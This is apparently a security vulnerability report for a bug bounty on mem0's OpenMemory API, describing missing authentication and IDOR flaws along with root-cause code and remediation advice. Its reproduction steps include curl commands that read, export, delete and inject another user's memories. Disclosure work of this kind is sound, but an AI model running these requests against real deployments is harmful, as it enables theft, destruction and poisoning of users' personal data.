# Security Vulnerability Report: Critical IDOR & Missing Authentication in OpenMemory API

## Report ID
BUG-MEM0-001

## Severity
**CRITICAL**

## Vulnerability Classification
- **CWE-862**: Missing Authorization
- **CWE-639**: Authorization Bypass Through User-Controlled Key
- **OWASP Top 10 2021**: A01:2021 – Broken Access Control

---

## Summary

The OpenMemory API (part of the mem0 project) has **NO authentication mechanism** and allows **complete unauthorized access** to all user data through Insecure Direct Object References (IDOR). Any attacker can read, modify, delete, or export **any user's memories** simply by specifying the target user's `user_id` parameter in API requests.

This vulnerability enables:
- **Complete data breach**: Access to all memories for any user
- **Data manipulation**: Creating, updating, or deleting memories for any user
- **Mass data exfiltration**: Exporting complete backups of any user's data
- **Account takeover**: Complete control over any user's account

---

## Affected Components

**Repository**: mem0 (https://github.com/mem0ai/mem0)
**Branch**: main
**Component**: OpenMemory API
**Version**: 1.0.0

### Affected Files:
- `/openmemory/api/main.py` - No authentication middleware configured
- `/openmemory/api/app/routers/memories.py` - All memory endpoints
- `/openmemory/api/app/routers/apps.py` - All app management endpoints
- `/openmemory/api/app/routers/backup.py` - Backup export/import endpoints
- `/openmemory/api/app/routers/config.py` - Configuration endpoints
- `/openmemory/api/app/routers/stats.py` - Statistics endpoints

### Affected Endpoints:
```
GET    /api/v1/memories/                    # List memories
POST   /api/v1/memories/                    # Create memory
GET    /api/v1/memories/{memory_id}         # Get specific memory
PUT    /api/v1/memories/{memory_id}         # Update memory
DELETE /api/v1/memories/                    # Delete memories
POST   /api/v1/memories/filter              # Filter memories
GET    /api/v1/memories/{memory_id}/related # Get related memories
POST   /api/v1/memories/actions/pause       # Pause memories
POST   /api/v1/backup/export                # Export user data
POST   /api/v1/backup/import                # Import user data
GET    /api/v1/apps/                        # List apps
PUT    /api/v1/apps/{app_id}                # Update app
```

---

## Steps to Reproduce

### Prerequisites:
- OpenMemory API running (default: http://localhost:8765)
- No credentials or authentication required

### Exploitation Steps:

#### **Scenario 1: Unauthorized Memory Access**

1. **Target Identification**: Identify a victim's `user_id` (e.g., "alice@example.com", "default_user", or any string identifier)

2. **List All Memories**:
   ```bash
   curl "http://localhost:8765/api/v1/memories/?user_id=victim_user&page=1&size=100"
   ```

3. **Response**: API returns complete list of victim's memories without any authentication:
   ```json
   {
     "items": [
       {
         "id": "uuid-here",
         "content": "Sensitive personal information...",
         "created_at": "2024-01-01T00:00:00",
         "app_name": "openmemory",
         "metadata_": {...}
       }
     ],
     "total": 50,
     "page": 1
   }
   ```

#### **Scenario 2: Unauthorized Data Export**

1. **Export Complete Backup**:
   ```bash
   curl -X POST http://localhost:8765/api/v1/backup/export \
     -H "Content-Type: application/json" \
     -d '{
       "user_id": "victim_user",
       "include_vectors": true
     }' \
     --output stolen_data.zip
   ```

2. **Result**: Complete backup of victim's data downloaded as ZIP file containing:
   - All memories in JSON format
   - Vector embeddings
   - Metadata and categories
   - Complete access history

#### **Scenario 3: Data Manipulation**

1. **Delete Victim's Memories**:
   ```bash
   curl -X DELETE http://localhost:8765/api/v1/memories/ \
     -H "Content-Type: application/json" \
     -d '{
       "user_id": "victim_user",
       "memory_ids": ["uuid-1", "uuid-2", "uuid-3"]
     }'
   ```

2. **Result**: Victim's memories are permanently deleted without authentication

#### **Scenario 4: Create Malicious Memories**

1. **Inject False Memories**:
   ```bash
   curl -X POST http://localhost:8765/api/v1/memories/ \
     -H "Content-Type: application/json" \
     -d '{
       "user_id": "victim_user",
       "text": "Injected malicious memory content",
       "metadata": {"injected": true},
       "app": "openmemory"
     }'
   ```

2. **Result**: Attacker creates memories in victim's account that will influence AI responses

---

## Proof of Concept

A complete proof-of-concept script is available at:
`/home/user/mem0/security_research/poc_idor_memory_access.py`

### Running the POC:
```bash
cd /home/user/mem0/security_research
python3 poc_idor_memory_access.py
```

### Expected Output:
The POC demonstrates:
1. Listing victim's memories without authentication
2. Reading sensitive memory content
3. Exporting complete data backups
4. Potential for data manipulation and deletion

---

## Root Cause Analysis

### Code Analysis:

**File**: `/openmemory/api/main.py`
```python
app = FastAPI(title="OpenMemory API")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# NO AUTHENTICATION MIDDLEWARE CONFIGURED
# Endpoints are directly exposed without auth
```

**File**: `/openmemory/api/app/routers/memories.py:101-125`
```python
@router.get("/", response_model=Page[MemoryResponse])
async def list_memories(
    user_id: str,  # ❌ VULNERABILITY: Untrusted user input
    app_id: Optional[UUID] = None,
    # ... other parameters
    db: Session = Depends(get_db)
):
    user = db.query(User).filter(User.user_id == user_id).first()
    if not user:
        raise HTTPException(status_code=404, detail="User not found")

    # ❌ NO AUTHENTICATION CHECK
    # ❌ NO AUTHORIZATION CHECK
    # ❌ Directly queries database with attacker-controlled user_id

    query = db.query(Memory).filter(
        Memory.user_id == user.id,  # Uses attacker-provided user_id
        # ...
    )
```

### Security Flaws:

1. **No Authentication Layer**:
   - No JWT tokens, API keys, or session management
   - No authentication middleware in FastAPI app
   - No identity verification

2. **User ID as Direct Input**:
   - `user_id` accepted as query parameter
   - No validation that requester owns the user_id
   - Direct database queries with untrusted input

3. **No Authorization Checks**:
   - No permission verification before data access
   - No ownership validation
   - No role-based access control

4. **Complete Trust in User Input**:
   - API assumes all requests are legitimate
   - No session management
   - No audit logging of access

---

## Impact Assessment

### Confidentiality Impact: **CRITICAL**
- Complete loss of data confidentiality
- Access to all users' personal memories and sensitive information
- Exposure of AI conversation history and preferences
- Potential exposure of healthcare data, financial information, personal conversations

### Integrity Impact: **CRITICAL**
- Ability to modify any user's memories
- Injection of false memories to manipulate AI behavior
- Deletion of critical user data
- Data corruption through malicious imports

### Availability Impact: **HIGH**
- Mass deletion of memories
- Database pollution
- Denial of service through resource exhaustion

### Business Impact:
- **Regulatory Violations**: GDPR, CCPA, HIPAA violations
- **Reputation Damage**: Complete loss of user trust
- **Legal Liability**: Class action lawsuits, regulatory fines
- **Data Breach**: Disclosure requirements, breach notifications

### Attack Scenarios:

1. **Mass Data Breach**:
   - Enumerate user IDs through UI, logs, or error messages
   - Export all user data systematically
   - Sell or publish sensitive personal information

2. **AI Manipulation**:
   - Inject malicious memories to influence AI responses
   - Create false user preferences
   - Manipulate AI assistants to provide harmful advice

3. **Competitor Intelligence**:
   - Access business users' memories
   - Steal proprietary information stored in memories
   - Gain competitive advantage

4. **Targeted Attacks**:
   - Delete specific user's critical memories
   - Plant false memories for social engineering
   - Frame users by creating incriminating memories

---

## Mitigation Analysis

### Current Mitigations: **NONE**

There are **NO effective mitigations** in place:
- ❌ No authentication required
- ❌ No authorization checks
- ❌ No rate limiting
- ❌ No audit logging
- ❌ No IP-based restrictions
- ❌ No session management

### Attempted Defenses: **INEFFECTIVE**

The code includes a `check_memory_access_permissions()` function in `/openmemory/api/app/utils/permissions.py`, but it:
- Only checks if memory is active and app is not paused
- Does NOT verify user identity
- Does NOT prevent IDOR attacks
- Is insufficient for access control

---

## Remediation Recommendations

### Immediate Actions (P0 - Critical):

1. **Implement Authentication**:
   ```python
   from fastapi import Depends, HTTPException, status
   from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials

   security = HTTPBearer()

   async def verify_token(credentials: HTTPAuthorizationCredentials = Depends(security)):
       token = credentials.credentials
       # Verify JWT token
       payload = verify_jwt_token(token)
       if not payload:
           raise HTTPException(
               status_code=status.HTTP_401_UNAUTHORIZED,
               detail="Invalid authentication credentials"
           )
       return payload

   @router.get("/")
   async def list_memories(
       current_user: dict = Depends(verify_token),
       db: Session = Depends(get_db)
   ):
       # Use current_user from token, NOT from request parameter
       user = db.query(User).filter(User.user_id == current_user["user_id"]).first()
   ```

2. **Remove user_id from Request Parameters**:
   - Extract user identity from authenticated session/token
   - Never accept user_id as a parameter for authorization decisions

3. **Implement Authorization Checks**:
   ```python
   def verify_resource_ownership(resource_owner_id: UUID, current_user_id: UUID):
       if resource_owner_id != current_user_id:
           raise HTTPException(
               status_code=status.HTTP_403_FORBIDDEN,
               detail="Access denied"
           )
   ```

4. **Add Session Management**:
   - Implement JWT or session-based authentication
   - Require authentication for all sensitive endpoints
   - Use secure session cookies or bearer tokens

### Short-term Actions (P1 - High):

1. **Audit Logging**:
   - Log all access attempts with timestamps, IPs, and user IDs
   - Monitor for suspicious access patterns
   - Alert on unauthorized access attempts

2. **Rate Limiting**:
   - Prevent mass enumeration attacks
   - Limit API requests per user/IP
   - Implement exponential backoff

3. **Input Validation**:
   - Validate all user inputs
   - Use allowlists for user IDs if applicable
   - Sanitize and validate all parameters

### Long-term Actions (P2 - Medium):

1. **Security Headers**:
   - Implement proper CORS policies (not `allow_origins=["*"]`)
   - Add security headers (CSP, HSTS, etc.)
   - Enable CSRF protection

2. **Comprehensive Security Review**:
   - Conduct full security audit of codebase
   - Implement security testing in CI/CD
   - Add automated security scanning

3. **Security Training**:
   - Train developers on secure coding practices
   - Implement secure development lifecycle
   - Regular security awareness training

---

## Timeline

- **Vulnerability Discovered**: 2025-11-06
- **Analysis Completed**: 2025-11-06
- **POC Developed**: 2025-11-06
- **Report Submitted**: 2025-11-06

---

## References

- **CWE-862**: Missing Authorization
  https://cwe.mitre.org/data/definitions/862.html

- **CWE-639**: Authorization Bypass Through User-Controlled Key
  https://cwe.mitre.org/data/definitions/639.html

- **OWASP API Security Top 10 - API1:2023 Broken Object Level Authorization**
  https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/

- **OWASP Top 10:2021 - A01 Broken Access Control**
  https://owasp.org/Top10/A01_2021-Broken_Access_Control/

---

## Researcher Information

Security Researcher participating in Block Open Source Bugcrowd program
Submitted via: GitHub Security Advisory / Bugcrowd platform

---

## Disclosure Policy

This vulnerability is reported in accordance with responsible disclosure principles:
- Private disclosure to maintainers
- Reasonable time for remediation
- Public disclosure only after fix is available
- No exploitation of production systems

---

## Appendix: Additional Evidence

### Code References:

1. **Main API Entry Point** (`/openmemory/api/main.py:13-21`):
   - No authentication middleware configured
   - CORS allows all origins with credentials

2. **Memory Listing Endpoint** (`/openmemory/api/app/routers/memories.py:101`):
   - Accepts user_id as parameter
   - No authentication required

3. **Backup Export Endpoint** (`/openmemory/api/app/routers/backup.py:239`):
   - Allows exporting any user's data
   - No ownership verification

### Attack Surface:
- **6 router modules** with multiple endpoints each
- **15+ vulnerable endpoints** accepting user_id parameter
- **100% of API endpoints** lack authentication

### Exploitability:
- **Exploit Complexity**: TRIVIAL - No special tools or knowledge required
- **Attack Vector**: NETWORK - Remotely exploitable via HTTP API
- **Privileges Required**: NONE - No authentication needed
- **User Interaction**: NONE - Fully automated exploitation possible

---

**END OF REPORT**
